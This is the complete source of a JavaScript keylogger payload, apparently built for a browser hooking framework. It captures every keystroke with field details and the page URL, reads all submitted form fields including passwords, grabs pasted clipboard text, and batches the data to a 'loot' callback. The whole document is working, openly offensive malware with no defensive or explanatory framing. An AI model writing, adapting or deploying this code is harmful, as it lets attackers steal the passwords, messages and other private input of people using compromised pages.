// Keystroke logger with form submission and paste capture
(async function(args, report) {
  var buffer = [];
  var batchInterval = (args && args.interval) || 5000;
  var maxBuffer = (args && args.maxBuffer) || 500;
  var active = true;

  function getTarget(el) {
    if (!el) return { tag: 'unknown' };
    return {
      tag: el.tagName ? el.tagName.toLowerCase() : 'unknown',
      id: el.id || null,
      name: el.name || null,
      type: el.type || null,
      className: (el.className && typeof el.className === 'string') ? el.className.substring(0, 50) : null,
      placeholder: el.placeholder || null
    };
  }

  function onKey(e) {
    if (!active) return;
    buffer.push({
      key: e.key,
      code: e.code,
      shift: e.shiftKey,
      ctrl: e.ctrlKey,
      alt: e.altKey,
      meta: e.metaKey,
      target: getTarget(e.target),
      url: window.location.href,
      ts: Date.now()
    });
    if (buffer.length >= maxBuffer) flush();
  }

  function onSubmit(e) {
    if (!active) return;
    var form = e.target;
    var formData = {};
    try {
      var inputs = form.querySelectorAll('input, textarea, select');
      for (var i = 0; i < inputs.length; i++) {
        var inp = inputs[i];
        var name = inp.name || inp.id || ('field_' + i);
        if (inp.type === 'password') {
          formData[name] = { value: inp.value, type: 'password' };
        } else if (inp.type !== 'hidden' || inp.value) {
          formData[name] = { value: inp.value, type: inp.type || 'text' };
        }
      }
    } catch(ex) {}

    try {
      _loot({
        type: 'form_submit',
        action: form.action,
        method: form.method,
        fields: formData,
        url: window.location.href,
        ts: Date.now()
      });
    } catch(_) {}
  }

  function onPaste(e) {
    if (!active) return;
    try {
      var pasted = (e.clipboardData || window.clipboardData).getData('text');
      if (pasted) {
        buffer.push({
          key: '[PASTE]',
          pasted: pasted.substring(0, 1000),
          target: getTarget(e.target),
          url: window.location.href,
          ts: Date.now()
        });
      }
    } catch(ex) {}
  }

  var _loot = (report && report.loot) ? report.loot : report;

  function flush() {
    if (buffer.length === 0) return;
    var batch = buffer.splice(0, buffer.length);
    try {
      _loot({
        type: 'keystrokes',
        keys: batch,
        count: batch.length,
        url: window.location.href,
        ts: Date.now()
      });
    } catch(_) {}
  }

  report.listen(document, 'keydown', onKey, true);
  report.listen(document, 'submit', onSubmit, true);
  report.listen(document, 'paste', onPaste, true);

  report.setInterval(flush, batchInterval);

  return {
    persistent: true,
    stop: function() {
      active = false;
      flush();
    }
  };
})
